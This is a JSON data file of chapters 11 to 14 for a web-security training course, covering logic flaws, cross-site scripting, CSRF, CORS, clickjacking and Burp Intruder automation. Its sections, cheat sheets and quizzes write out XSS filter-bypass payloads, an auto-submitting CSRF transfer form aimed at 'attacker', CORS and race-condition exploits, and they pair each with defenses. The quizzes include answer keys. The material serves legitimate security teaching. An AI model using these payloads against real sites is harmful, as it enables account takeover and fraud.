        "correctIndex": 1,
        "explanation": "The server must rigorously validate all mathematical inputs, ensuring quantities are strictly positive integers (quantity >= 1) prior to calculating order totals.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch11-code-1",
        "question": "Code review: `if (user.balance >= amount) { sleep(50ms); user.balance -= amount; }` without a DB transaction/lock. How can an attacker exploit this?",
        "options": [
          "Cross-Site Request Forgery",
          "Race condition (TOCTOU): send 10 concurrent withdrawal requests so all pass the balance check before any subtraction commits",
          "Buffer overflow",
          "Clickjacking"
        ],
        "correctIndex": 1,
        "explanation": "This Time-of-Check to Time-of-Use (TOCTOU) flaw lets parallel requests overdraw the balance. Fix it with atomic conditional SQL updates (`WHERE balance >= ?`) inside a transaction.",
        "difficulty": "Hard"
      }
    ],
    "level": "Intermediate",
    "topics": [
      {
        "title": "Logic Flaw Fundamentals",
        "subtopics": [
          "The Nature of Logic Flaws"
        ]
      },
      {
        "title": "Real-World Logic Flaws",
        "subtopics": [
          "Example 1: Asking the Oracle",
          "Example 2: Fooling a Password Change Function",
          "Example 3: Proceeding to Checkout",
          "Example 4: Rolling Your Own Insurance",
          "Example 5: Breaking the Bank",
          "Example 6: Beating a Business Limit",
          "Example 7: Cheating on Bulk Discounts",
          "Example 8: Escaping from Escaping",
          "Example 9: Invalidating Input Validation",
          "Example 10: Abusing a Search Function",
          "Example 11: Snarfing Debug Messages",
          "Example 12: Racing Against the Login"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Avoiding Logic Flaws",
          "Summary",
          "Questions"
        ]
      }
    ],
    "labLink": {
      "lab": "logic",
      "label": "Launch Business Logic Lab"
    },
    "cheatSheet": [
      {
        "title": "Negative Quantity",
        "probe": "quantity=1",
        "payload": "quantity=-100 (or price=0.001)",
        "defense": "Validate positive bounds & compute totals server-side."
      },
      {
        "title": "Step Skipping",
        "probe": "POST /checkout/confirm",
        "payload": "Replay final step before /payment succeeds",
        "defense": "Verify finite state machine transitions in server DB."
      },
      {
        "title": "Race Condition",
        "probe": "Single-use coupon redeem",
        "payload": "Send 10 parallel requests via Burp Turbo Intruder",
        "defense": "Use DB transactions, row locks, and atomic updates."
      },
      {
        "title": "Client State Flag",
        "probe": "{\"paymentDone\": false}",
        "payload": "Send {\"action\":\"confirm\",\"paymentDone\":true} via cURL/Burp",
        "defense": "Verify payment status from server DB/webhook; return HTTP 403 if unpaid."
      }
    ]
  },
  {
    "id": "ch12",
    "number": 12,
    "title": "Chapter 12: Attacking Users: Cross-Site Scripting",
    "subtitle": "Reflected, Stored & DOM-Based XSS Exploitation",
    "icon": "code",
    "category": "Client-Side Attacks",
    "readingTime": "35 min",
    "overview": "Master the primary client-side vulnerability: Cross-Site Scripting (XSS). Dissect Reflected, Stored, and DOM-based XSS, payload construction, context breakouts (HTML, attribute, JavaScript), CSP bypasses, and defenses.",
    "sections": [
      {
        "id": "ch12-varieties",
        "title": "Varieties of XSS: Reflected, Stored & DOM-Based",
        "content": "\n### The Three Classes of Cross-Site Scripting\n\nXSS occurs when an application includes untrusted user data in a web page without proper validation or contextual escaping, allowing an attacker to execute arbitrary JavaScript in the victim's browser context.\n\n```\n1. Reflected XSS (Non-Persistent):\n   Attacker URL (?q=<script>...) ---> Victim Clicks ---> Server reflects script in response ---> Browser executes!\n\n2. Stored XSS (Persistent):\n   Attacker posts comment (<script>...) ---> Saved in DB ---> Every user viewing comment executes script!\n\n3. DOM-Based XSS:\n   Server response is benign! Client-side JS reads data from a Source (location.search) and passes it to an unsafe Sink (innerHTML, eval()).\n```\n\n#### Anatomy of DOM-Based XSS\n* **Sources**: `location.search`, `location.hash`, `document.referrer`, `window.name`, `postMessage`.\n* **Sinks**: `element.innerHTML`, `document.write()`, `eval()`, `setTimeout()`, `location.href`.\n\n```javascript\n// Vulnerable Client-Side JavaScript\nconst query = new URLSearchParams(window.location.search).get('name');\ndocument.getElementById('greeting').innerHTML = \"Hello \" + query; // DANGEROUS SINK!\n// Payload: ?name=<img src=x onerror=alert(document.domain)>\n```\n",
        "keyTakeaways": [
          "Stored XSS has the highest severity because it triggers automatically for any user viewing the page.",
          "DOM XSS executes entirely on the client without the payload necessarily ever touching the server."
        ]
      },
      {
        "id": "ch12-exploitation",
        "title": "Context Breakouts, Filter Evasion & Defenses",
        "content": "\n### Context is Everything in XSS\n\nThe required payload depends entirely on **where** the input reflects:\n\n#### 1. HTML Body Context\n* Reflection: `<div>USER_INPUT</div>`\n* Payload: `<script>alert(1)</script>` or `<img src=x onerror=alert(1)>`\n\n#### 2. HTML Attribute Context\n* Reflection: `<input type=\"text\" name=\"city\" value=\"USER_INPUT\">`\n* Payload: `\" onfocus=\"alert(1)\" autofocus=\"`\n* Result: `<input type=\"text\" name=\"city\" value=\"\" onfocus=\"alert(1)\" autofocus=\"\">`\n\n#### 3. JavaScript Variable Context\n* Reflection: `<script> let search = 'USER_INPUT'; </script>`\n* Payload: `'; alert(1); //`\n* Result: `<script> let search = ''; alert(1); //'; </script>`\n\n#### Modern Defenses Against XSS\n1. **Context-Aware Output Encoding**:\n   * HTML Entity Encoding (`&quot;`, `&amp;`, `&#x27;`) for HTML contexts.\n   * JavaScript hex encoding (`\\x27`, `\\u0027`) inside script tags.\n2. **Content Security Policy (CSP)**:\n   * Header: `Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m';`\n   * Blocks inline scripts lacking the secret per-request cryptographic nonce.\n3. **Safe DOM APIs**:\n   * Use `element.textContent = data;` instead of `element.innerHTML`.\n",
        "keyTakeaways": [
          "Output encoding must match the exact execution context (HTML, attribute, JS variable, CSS).",
          "CSP provides defense-in-depth, preventing unauthorized script execution even if reflection occurs."
        ]
      },
      {
        "id": "ch12-interview-deep-dive",
        "title": "Interview Deep-Dives, Bypasses & Q&A",
        "content": "### Interview Deep-Dives & Real-World Bypasses\n\n\n#### DOM-Based XSS Vulnerabilities\n\nIn DOM XSS, the payload is read from a DOM source and passed to an execution sink directly in client-side JavaScript, frequently without the payload ever reaching the backend web server.\n\n```\n// DANGEROUS SOURCES:\nlocation.search, location.hash, document.referrer, window.name, postMessage\n\n// DANGEROUS SINKS:\nelement.innerHTML, document.write(), eval(), setTimeout(str), location.href\n\n// VULNERABLE PATTERN:\nconst param = new URLSearchParams(window.location.search).get('user');\ndocument.getElementById('welcome').innerHTML = \"Hello \" + param; // SINK!\n// Payload: ?user=<img src=x onerror=alert(document.domain)>\n\n// SECURE PATTERN:\ndocument.getElementById('welcome').textContent = \"Hello \" + param; // Safe text\n```\n\n> **Q: Can server-side output encoding prevent DOM-based XSS? \u2014 A: No. If the client JavaScript takes data from location.hash and writes it to innerHTML, server-side encoding is completely bypassed because the payload never touched the server.**\n\n#### Preventing XSS Attacks\n\nXSS defense requires context-aware output encoding matching the injection slot (HTML body, attribute, script tag, URL), combined with Content Security Policy (CSP).\n\n```\n// HTML Context: Encode &, <, >, \", '\n<div>{{ user_input | escape }}</div> -> &lt;script&gt;\n\n// JavaScript Context: Hex encode non-alphanumerics\n<script>\n  let username = \"\\x3cscript\\x3e\"; // NEVER use HTML entity encoding inside script tags!\n</script>\n\n// Modern Defense-in-Depth: Content Security Policy (CSP)\nContent-Security-Policy: default-src 'self'; script-src 'self' 'nonce-EDNnf03nceIOfn39fn3e9h3sdfa' 'strict-dynamic'; object-src 'none'; base-uri 'none';\n```\n\n> **Q: Why is HTML entity encoding inside a <script> block insufficient to prevent XSS? \u2014 A: Browsers do not parse HTML entities inside script tags. In JavaScript context, characters must be Unicode or hex encoded (\\x27, \\u0027) to neutralize execution.**",
        "keyTakeaways": [
          "Remediate DOM XSS in client-side code by replacing execution sinks (innerHTML) with text sinks (textContent) or using DOMPurify.",
          "Apply encoding tailored specifically to the context (HTML, attribute, JavaScript, or URL) and deploy strict nonce-based CSP."
        ]
      },
      {
        "id": "ch12-lab-playbook",
        "title": "Step-by-Step XSS Playbook: 3 Contexts, Filter Bypasses & CSP",
        "content": "\n### Mastering Context Breakouts & Filter Evasion\n\nEvery XSS test starts by looking at **how** your input appears in the rendered HTML source, then picking a payload that matches both the **Context** and the active **Filter**:\n\n#### 1. Matching the Three Reflection Contexts\n| Context | Server Output Template | Breakout Payload | Why It Works |\n| :--- | :--- | :--- | :--- |\n| **HTML Body** | `<div>INPUT</div>` | `<img src=x onerror=alert(1)>` | Injects a brand-new HTML tag with an event handler. |\n| **HTML Attribute** | `<input type=\"text\" value=\"INPUT\">` | `\" onmouseover=alert(1) x=\"` | Closes the `value=\"` double quote cleanly and injects an attribute event handler. |\n| **JavaScript String** | `<script>var user = \"INPUT\";</script>` | `\";alert(1);//` | Closes the JS double-quoted string (`\"`), ends the statement (`;`), runs JS, and comments out the trailing `\";`. |\n*(Note: Always inspect whether the server wraps JS strings in single quotes `'` or double quotes `\"`, and match your breakout quote!)*\n\n#### 2. Naive Filter Bypass (Easy/Medium)\n* If the server only strips `<script>` and `</script>` literally once:\n  * **Nested Tag Trick**: `<scr<script>ipt>alert(1)</scr</script>ipt>` — removing the inner `<script>` stitches the outer letters back into `<script>`!\n  * **Event Handler Tags**: `<img src=x onerror=alert(1)>` needs no `<script>` tag at all.\n\n#### 3. Hard Blacklist Bypass (`<script`, `onerror`, `onload` Blocked)\n* When filters strip `<script`, `onerror`, and `onload` (often case-sensitively!):\n  * **Alternative Events + `<svg>`**: Use `<svg/onmouseover=alert(1)>` or `<details open ontoggle=alert(1)>`.\n  * **Mixed-Case Evasion**: Because HTML tag and attribute names are case-insensitive in browsers, `oNeRrOr` bypasses case-sensitive `.replace('onerror', '')` filters: `<img src=x oNeRrOr=alert(1)>`.\n  * In **Attribute** and **JS String** contexts, `\" onmouseover=alert(1) x=\"` and `\";alert(1);//` already avoid `<script`, `onerror`, and `onload` completely!\n\n#### 4. Patched Mode: Context Encoding + CSP\n* Properly encoding special characters per context neutralizes breakouts, while the **CSP (`Content-Security-Policy`)** HTTP security header gives crucial **defense-in-depth** by instructing the browser to block inline scripts and `on*` event handlers even if reflection occurs.\n",
        "keyTakeaways": [
          "Match your quote breakout (`\"` vs `'`) to the exact HTML Attribute or JS String template.",
          "Bypass `<script`/`onerror`/`onload` blacklists with `<svg/onmouseover=alert(1)>` or mixed case like `oNeRrOr`.",
          "Pair context-aware encoding with a strict CSP (Content-Security-Policy) header for defense-in-depth."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch12-1",
        "question": "What is the key characteristic of DOM-Based XSS that distinguishes it from Reflected and Stored XSS?",
        "options": [
          "DOM XSS only runs on Internet Explorer.",
          "The vulnerability exists entirely in client-side code: the payload is read from a DOM source and passed to an execution sink without needing server-side reflection.",
          "DOM XSS requires SQL injection to function.",
          "DOM XSS can only steal passwords, not session cookies."
        ],
        "correctIndex": 1,
        "explanation": "In DOM-based XSS, the malicious script is executed because the client's own JavaScript code takes user data from a source (like the URL hash) and writes it into an execution sink (like innerHTML), often without the payload ever reaching the backend server.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch12-2",
        "question": "If user input is reflected inside an HTML attribute: `<input value=\"USER_INPUT\">`, what payload breaks out of the attribute?",
        "options": [
          "`' OR '1'='1`",
          "`\" onmouseover=\"alert(1)`",
          "`../../../../etc/passwd`",
          "`<script>alert(1)</script>`"
        ],
        "correctIndex": 1,
        "explanation": "Because the attribute is enclosed in double quotes, injecting a double quote `\"` closes the attribute, allowing the attacker to inject event handlers like `onmouseover=\"alert(1)\"` or `autofocus onfocus=\"...\"`.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch12-3",
        "question": "Which DOM manipulation property is safe against XSS when rendering untrusted user text?",
        "options": [
          "`element.innerHTML`",
          "`document.write()`",
          "`element.textContent`",
          "`eval()`"
        ],
        "correctIndex": 2,
        "explanation": "`textContent` treats all input strictly as plain text, ensuring that HTML tags and script delimiters are rendered literally on screen without being parsed as executable markup.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch12-code-1",
        "question": "Code review: `el.innerHTML = 'No results for: ' + searchQuery`. Which single change fixes this DOM-based XSS vulnerability?",
        "options": [
          "Strip `<script>` tags with `.replace('<script>', '')`",
          "Use `el.textContent = 'No results for: ' + searchQuery`",
          "Move the code into a `try/catch` block",
          "Convert `searchQuery` to lowercase"
        ],
        "correctIndex": 1,
        "explanation": "`textContent` inserts characters strictly as literal text without invoking the HTML parser, completely eliminating DOM XSS for plain text rendering.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch12-code-2",
        "question": "A WAF strips `<script>` and `</script>` once (non-recursively, case-sensitive). Which payload bypasses it?",
        "options": [
          "`<script>alert(1)</script>`",
          "`<scr<script>ipt>alert(1)</scr</script>ipt>` or `<img src=x onerror=alert(1)>`",
          "`console.log(1)`",
          "`alert('safe')`"
        ],
        "correctIndex": 1,
        "explanation": "Non-recursive stripping collapses `<scr<script>ipt>` into `<script>`, and alternative vectors like `<img onerror=...>` or `<svg onload=...>` bypass tag blacklists altogether.",
        "difficulty": "Medium"
      }
    ],
    "level": "Intermediate",
    "topics": [
      {
        "title": "Varieties of XSS",
        "subtopics": [
          "Reflected XSS Vulnerabilities",
          "Stored XSS Vulnerabilities",
          "DOM-Based XSS Vulnerabilities"
        ]
      },
      {
        "title": "XSS Attacks in Action",
        "subtopics": [
          "Real-World XSS Attacks",
          "Payloads for XSS Attacks",
          "Delivery Mechanisms for XSS Attacks"
        ]
      },
      {
        "title": "Finding and Exploiting XSS Vulnerabilities",
        "subtopics": [
          "Finding and Exploiting Reflected XSS Vulnerabilities",
          "Finding and Exploiting Stored XSS Vulnerabilities",
          "Finding and Exploiting DOM-Based XSS Vulnerabilities"
        ]
      },
      {
        "title": "Preventing XSS Attacks",
        "subtopics": [
          "Preventing Reflected and Stored XSS",
          "Preventing DOM-Based XSS"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ],
    "labLink": {
      "lab": "xss",
      "label": "Launch Live XSS Lab"
    },
    "cheatSheet": [
      {
        "title": "Basic Reflection",
        "probe": "<script>alert(1)</script>",
        "payload": "<img src=x onerror=alert(1)>",
        "defense": "Context-aware HTML/JS/URL encoding; avoid innerHTML."
      },
      {
        "title": "Naive Strip Bypass",
        "probe": "<scr<script>ipt>alert(1)</script>",
        "payload": "<img src=x onerror=alert(1)> or \" onmouseover=alert(1) x=\"",
        "defense": "Never blacklist tags; encode output or use DOMPurify."
      },
      {
        "title": "Hard Filter & JS Breakout",
        "probe": "Blocks <script, onerror, onload",
        "payload": "<svg/onmouseover=alert(1)> or <img src=x oNeRrOr=alert(1)> | JS: \";alert(1);//",
        "defense": "Context-aware encoding + strict Content-Security-Policy (CSP) header."
      },
      {
        "title": "DOM XSS Sinks",
        "probe": "innerHTML, eval(), document.write()",
        "payload": "location.hash -> innerHTML",
        "defense": "Use textContent, createElement(), and strict CSP."
      }
    ]
  },
  {
    "id": "ch13",
    "number": 13,
    "title": "Chapter 13: Attacking Users: Other Techniques",
    "subtitle": "CSRF, Clickjacking, SOP, CORS & Client-Side Injections",
    "icon": "user-x",
    "category": "Client-Side Attacks",
    "readingTime": "30 min",
    "overview": "Investigate attacks against the user beyond XSS: Cross-Site Request Forgery (CSRF), UI Redressing (Clickjacking), Same-Origin Policy (SOP) bypasses, Cross-Origin Resource Sharing (CORS) misconfigurations, and Open Redirects.",
    "sections": [
      {
        "id": "ch13-csrf-deep",
        "title": "Cross-Site Request Forgery (CSRF) \u2014 Attack & Defense",
        "content": "\n### How CSRF Actually Works\nBrowsers automatically attach **cookies** (like session IDs) to every request going to `bank.example`, even when the request originates from `evil.example`.\n\n```html\n<!-- Victim visits evil.example while logged into bank.example -->\n<form action=\"https://bank.example/transfer\" method=\"POST\" id=\"f\">\n  <input type=\"hidden\" name=\"to\" value=\"attacker\">\n  <input type=\"hidden\" name=\"amount\" value=\"5000\">\n</form>\n<script>document.getElementById('f').submit();</script>\n```\n\n### Why It Succeeds\n1. State-changing action relies **only** on cookies for authentication.\n2. No unpredictable anti-CSRF token bound to the user's session.\n3. Cookie lacks `SameSite=Lax` or `SameSite=Strict`.\n\n### 3-Layer Defense\n1. **Synchronizer Anti-CSRF Token**: Generate a CSPRNG token per session, embed in forms/headers (`X-CSRF-Token`), verify with constant-time compare (`hmac.compare_digest`).\n2. **`SameSite` Cookies**: `Set-Cookie: sid=...; Secure; HttpOnly; SameSite=Lax` (or `Strict` for banking/admin).\n3. **Origin / Referer Check**: Reject state-changing requests whose `Origin` does not match your allowlist. *(Also verify JSON APIs enforce `Content-Type: application/json` + CORS.)*\n",
        "keyTakeaways": [
          "Test CSRF by deleting the token parameter completely, sending an empty value, or swapping tokens from a second account.",
          "GET requests must NEVER change server state (transfers, deletes, email updates)."
        ]
      },
      {
        "id": "ch13-cors-clickjacking",
        "title": "CORS Misconfigurations, Clickjacking & Open Redirects",
        "content": "\n### 1. CORS (Cross-Origin Resource Sharing) Flaws\n**Same-Origin Policy (SOP)** blocks `evil.example` from reading `api.bank.example` responses \u2014 unless CORS headers explicitly relax it!\n```http\n# CRITICAL MISCONFIGURATION (reflects arbitrary Origin with credentials!)\nOrigin: https://evil.example\n--->\nAccess-Control-Allow-Origin: https://evil.example\nAccess-Control-Allow-Credentials: true\n```\n* **Common Bypasses**:\n  - Weak regex: `target.com.evil.com` or `eviltarget.com` matches `target.com`.\n  - Allowing `Origin: null` (achievable from sandboxed `<iframe>`!).\n* **Secure Fix**: Exact allowlist comparison against full origin (`scheme + host + port`). Never use `Allow-Credentials: true` with reflected or `null` origins.\n\n### 2. Clickjacking (UI Redressing)\nAttacker loads your page inside an invisible `<iframe>` (`opacity: 0`) aligned over a decoy button (\"Win Free Prize!\"). Clicking triggers your victim's real button (e.g., \"Delete Account\").\n* **Fix**: Send both modern CSP and legacy header:\n```http\nContent-Security-Policy: frame-ancestors 'none';\nX-Frame-Options: DENY\n```\n\n### 3. Open Redirects\nRedirect endpoints like `/login?next=https://evil.example` enable realistic phishing and OAuth `redirect_uri` token theft.\n* **Fix**: Allowlist relative paths starting with a single `/` (reject `//evil.example` and `\\\\evil.example`) or map redirect targets via server-side IDs.\n",
        "keyTakeaways": [
          "CORS is NOT a firewall \u2014 it only controls whether JavaScript on another origin can *read* the response.",
          "Always check `Origin: null` and prefix/suffix regex bugs when auditing CORS."
        ]
      },
      {
        "id": "ch13-postmessage-sop",
        "title": "WebSockets, postMessage & Client-Side State Attacks",
        "content": "\n### Cross-Window Messaging (`window.postMessage`)\nModern SPAs and embedded widgets communicate across iframes using `postMessage`.\n```javascript\n// VULNERABLE: never checks event.origin + writes to innerHTML!\nwindow.addEventListener('message', (e) => {\n  document.getElementById('chat').innerHTML = e.data;\n});\n\n// SECURE: strict origin check + safe textContent!\nwindow.addEventListener('message', (e) => {\n  if (e.origin !== 'https://trusted.example') return;\n  document.getElementById('chat').textContent = String(e.data);\n});\n```\n\n### Cross-Site WebSocket Hijacking (CSWSH)\nWebSocket handshakes (`Upgrade: websocket`) are exempt from SOP preflight and send cookies automatically. If the server does not verify the `Origin` header on handshake, a malicious site can open an authenticated WebSocket on the victim's behalf.\n* **Fix**: Strictly validate `Origin` during the HTTP Upgrade handshake and include a CSRF token in the handshake or initial auth frame.\n",
        "keyTakeaways": [
          "Every `postMessage` listener must validate `event.origin` AND use safe DOM sinks (`textContent`).",
          "Always validate the `Origin` header on WebSocket upgrade requests."
        ]
      },
      {
        "id": "ch13-lab-playbook",
        "title": "Step-by-Step CSRF & CORS Lab Playbook (Easy → Hard → Patched)",
        "content": "\n### Practical CSRF & CORS Exploitation Guide (Lab 12)\n\n#### 1. CSRF Scenarios\n* **Easy**: The endpoint accepts state changes (email update) with zero anti-CSRF token checks.\n* **Medium (Optional Token Bug)**: Developers sometimes write `if csrf_token and csrf_token != expected: block()`. Leaving `csrfToken` **empty/omitted** bypasses the check completely!\n* **Hard (Referer / Origin Substring Bug)**: If the server checks `\"webseclab.local\" in origin`, an attacker registers `https://webseclab.local.evil.com` — it passes the substring test!\n* **Patched**: Combine **exact Origin matching**, cryptographic anti-CSRF tokens, and **`SameSite=Strict` (or `Lax`)** session cookies.\n\n#### 2. CORS Scenarios\n* **Easy**: Reflecting any attacker `Origin: https://attacker.com` inside `Access-Control-Allow-Origin` along with `Access-Control-Allow-Credentials: true` allows cross-origin JS to read victim API keys.\n* **Medium (`Origin: null`)**: Blocking normal external domains is not enough if the server allows **`Origin: null`** (which attackers trigger from `<iframe sandbox>`!).\n* **Hard (Loose Prefix Match)**: Checking `origin.startswith(\"https://webseclab.local\")` is bypassed by **`https://webseclab.local.evil.com`**!\n",
        "keyTakeaways": [
          "Test omitting the `csrfToken` completely on CSRF endpoints and test `Origin: null` + prefix domains (`webseclab.local.evil.com`) on CORS APIs.",
          "Require `SameSite=Strict` cookies plus cryptographic tokens and exact Origin allowlists."
        ]
      }
    ],
    "labLink": {
      "lab": "csrf",
      "label": "Launch Live CSRF & CORS Lab"
    },
    "quiz": [
      {
        "id": "q-ch13-1",
        "question": "What is the primary mechanism of a Cross-Site Request Forgery (CSRF) attack?",
        "options": [
          "Stealing the victim's password from their local computer.",
          "Inducing the victim's browser to send an unwanted HTTP request to a target website where the victim is authenticated, leveraging the browser's automatic inclusion of session cookies.",
          "Cracking the SSL certificate of the web server.",
          "Injecting shellcode into the web server memory."
        ],
        "correctIndex": 1,
        "explanation": "CSRF exploits the fact that browsers automatically attach credentials (cookies, HTTP basic auth) to cross-origin requests, allowing an attacker's site to forge actions on behalf of the user.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch13-2",
        "question": "Which HTTP response header effectively prevents an application from being framed in an iframe, mitigating Clickjacking?",
        "options": [
          "`X-XSS-Protection: 1`",
          "`X-Frame-Options: DENY`",
          "`Content-Type: application/json`",
          "`Server: Apache`"
        ],
        "correctIndex": 1,
        "explanation": "X-Frame-Options: DENY instructs the browser never to render the page inside any <frame>, <iframe>, or <object>, completely defeating UI redressing.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch13-3",
        "question": "Why is the CORS configuration `Access-Control-Allow-Origin: *` combined with `Access-Control-Allow-Credentials: true` rejected by modern browsers?",
        "options": [
          "It causes infinite redirect loops.",
          "The W3C / WHATWG specification explicitly forbids combining wildcard origins with credential sharing to prevent total privacy collapse.",
          "Wildcards are not supported in HTTP headers.",
          "It breaks JSON parsing."
        ],
        "correctIndex": 1,
        "explanation": "The CORS specification explicitly prohibits returning `Access-Control-Allow-Origin: *` when `Access-Control-Allow-Credentials` is set to `true` to prevent unauthorized cross-origin reading of authenticated data.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch13-code-1",
        "question": "An API responds with `Access-Control-Allow-Origin: https://attacker.com` AND `Access-Control-Allow-Credentials: true` when given that `Origin` header. What is the impact?",
        "options": [
          "No impact; browsers block this combination",
          "Any malicious website can make authenticated cross-origin requests and read private victim data (e.g., API keys, emails)",
          "Only affects HTTP (non-TLS) sites",
          "Prevents clickjacking"
        ],
        "correctIndex": 1,
        "explanation": "Reflecting arbitrary Origin values alongside `Allow-Credentials: true` completely breaks the Same-Origin Policy confidentiality boundary for logged-in users.",
        "difficulty": "Medium"
      }
    ],
    "level": "Intermediate",
    "topics": [
      {
        "title": "Inducing User Actions",
        "subtopics": [
          "Request Forgery",
          "UI Redress"
        ]
      },
      {
        "title": "Capturing Data Cross-Domain",
        "subtopics": [
          "Capturing Data by Injecting HTML",
          "Capturing Data by Injecting CSS",
          "JavaScript Hijacking"
        ]
      },
      {
        "title": "The Same-Origin Policy Revisited",
        "subtopics": [
          "The Same-Origin Policy and Browser Extensions",
          "The Same-Origin Policy and HTML5",
          "Crossing Domains with Proxy Service Applications"
        ]
      },
      {
        "title": "Other Client-Side Injection Attacks",
        "subtopics": [
          "HTTP Header Injection",
          "Cookie Injection",
          "Open Redirection Vulnerabilities",
          "Client-Side SQL Injection",
          "Client-Side HTTP Parameter Pollution"
        ]
      },
      {
        "title": "Local Privacy Attacks",
        "subtopics": [
          "Persistent Cookies",
          "Cached Web Content",
          "Browsing History",
          "Autocomplete",
          "Flash Local Shared Objects",
          "Silverlight Isolated Storage",
          "Internet Explorer userData",
          "HTML5 Local Storage Mechanisms",
          "Preventing Local Privacy Attacks"
        ]
      },
      {
        "title": "Attacking ActiveX Controls",
        "subtopics": [
          "Finding ActiveX Vulnerabilities",
          "Preventing ActiveX Vulnerabilities"
        ]
      },
      {
        "title": "Attacking the Browser",
        "subtopics": [
          "Logging Keystrokes",
          "Stealing Browser History and Search Queries",
          "Enumerating Currently Used Applications",
          "Port Scanning",
          "Attacking Other Network Hosts",
          "Exploiting Non-HTTP Services",
          "Exploiting Browser Bugs",
          "DNS Rebinding",
          "Browser Exploitation Frameworks",
          "Man-in-the-Middle Attacks"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ],
    "labLink": {
      "lab": "ssrf",
      "label": "Launch SSRF Metadata Lab"
    },
    "cheatSheet": [
      {
        "title": "CSRF PoC Test",
        "probe": "POST without Origin/CSRF token",
        "payload": "Remove CSRF token parameter and replay from another origin",
        "defense": "Synchronizer CSRF token + SameSite=Lax/Strict cookie."
      },
      {
        "title": "CORS Reflection",
        "probe": "Origin: https://evil.example",
        "payload": "Check Access-Control-Allow-Origin + Allow-Credentials: true",
        "defense": "Never reflect arbitrary Origin headers with credentials."
      }
    ]
  },
  {
    "id": "ch14",
    "number": 14,
    "title": "Chapter 14: Automating Customized Attacks",
    "subtitle": "Fuzzing, Burp Intruder & Overcoming Automation Barriers",
    "icon": "zap",
    "category": "Tooling & Methodology",
    "readingTime": "25 min",
    "overview": "Learn to write custom attack automation and harness tools like Burp Suite Intruder. Master payload positions, attack types (Sniper, Pitchfork, Cluster Bomb), response analysis, and overcoming anti-automation defenses (CAPTCHA, CSRF, rate limits).",
    "sections": [
      {
        "id": "ch14-intruder-modes",
        "title": "Burp Intruder Attack Modes & Real-World Workflows",
        "content": "\n### Choosing the Right Attack Mode\n| Mode | Payload Sets | How Positions Fill | Best Real-World Use Case |\n|:---|:---|:---|:---|\n| **Sniper** | 1 | Inserts each payload into ONE position at a time | Fuzzing parameters, IDOR enumeration (`id=1..500`), single-user password guess |\n| **Battering Ram** | 1 | Inserts the SAME payload into ALL positions simultaneously | Testing duplicate parameters or matching fields |\n| **Pitchfork** | Multiple | Iterates payload sets in **parallel** (row 1+row 1, row 2+row 2) | Known `username:password` pairs (credential stuffing) or CSRF token pairing |\n| **Cluster Bomb** | Multiple | Tests **every combination** (Cartesian product) | Small username list \u00d7 common password list |\n\n### Spotting Interesting Responses (Not Just Status Code!)\nNever sort Intruder results by HTTP status alone \u2014 always inspect:\n1. **Response Length** (a 12-byte difference often means valid username or true blind SQLi!).\n2. **Response Time** (timing side-channel for bcrypt enumeration or time-based blind SQLi).\n3. **Grep - Match / Grep - Extract** (extract CSRF tokens, error keywords, or `FLAG{`).\n\n### Handling CSRF Tokens & Sessions Automatically\nWhen fuzzing a protected endpoint, configure **Burp Session Handling Rules + Macros**:\n1. Macro runs `GET /form` to grab a fresh CSRF token.\n2. Session rule automatically injects that token into the next Intruder/Repeater request.\n",
        "keyTakeaways": [
          "Pitchfork runs lists side-by-side; Cluster Bomb tests every possible combination.",
          "Always watch response length and response time \u2014 not just HTTP 200 vs 403."
        ]
      },
      {
        "id": "ch14-rate-limit-testing",
        "title": "Bypassing Naive Automation Defenses & Safe Fuzzing",
        "content": "\n### Responsible Fuzzing Principles\n* Always stay inside **authorized scope** and throttle requests (`threads=1\u20135`) so you do not cause Denial of Service (DoS) on staging or production systems.\n* Run destructive tests (`DELETE`, password resets, payment calls) only on dedicated test accounts.\n\n### Common Weak Defenses Audited in Penetration Tests\n* **IP-only rate limits** fooled by spoofed `X-Forwarded-For` headers (only when the reverse proxy trusts client-supplied headers!).\n* **Alternative endpoints** (`/api/mobile/login`, `/api/v2/auth`) lacking the throttling applied to `/login`.\n* **Case/whitespace variations** bypassing naive WAF signature rules.\n\n### Hardening Checklist\n* Derive real client IP only from trusted upstream proxies.\n* Enforce **per-account** + **per-IP** throttling inside a centralized gateway (Redis token bucket).\n* Add CAPTCHA / step-up verification after repeated failures.\n",
        "keyTakeaways": [
          "Rate limiting must protect every authentication route consistently \u2014 including mobile and legacy APIs.",
          "Always throttle fuzzers responsibly to avoid accidental DoS."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch14-1",
        "question": "Which Burp Intruder attack type tests every combination of multiple payload lists (Cartesian product)?",
        "options": [
          "Sniper",
          "Battering Ram",
          "Pitchfork",
          "Cluster Bomb"
        ],
        "correctIndex": 3,
        "explanation": "Cluster Bomb iterates through all possible permutations of multiple payload sets (e.g. testing 100 usernames against 100 passwords = 10,000 requests).",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch14-2",
        "question": "What is the primary indicator used to identify a successful hit or unique behavior during automated fuzzing?",
        "options": [
          "The color of the browser window.",
          "Differences in HTTP status code, response body byte length, or response timing compared to the baseline response.",
          "Whether the computer fan speeds up.",
          "The font family used by the server."
        ],
        "correctIndex": 1,
        "explanation": "Security testers sort Intruder results by response status code, content length, and response time to spot anomalies, error traces, or successful logins.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch14-3",
        "question": "How can a penetration tester automate requests against an endpoint protected by single-use anti-CSRF tokens?",
        "options": [
          "By turning off the internet connection.",
          "By configuring a session handling Macro that issues a GET request to harvest a fresh token before each attack request is dispatched.",
          "By deleting all cookies.",
          "By encoding payloads in UTF-16."
        ],
        "correctIndex": 1,
        "explanation": "Burp Suite Macros can be chained with session handling rules to request the form, extract the dynamically generated anti-CSRF token, and insert it into the automated request parameter.",
        "difficulty": "Hard"
      }
    ],
    "level": "Advanced",
    "topics": [
      {
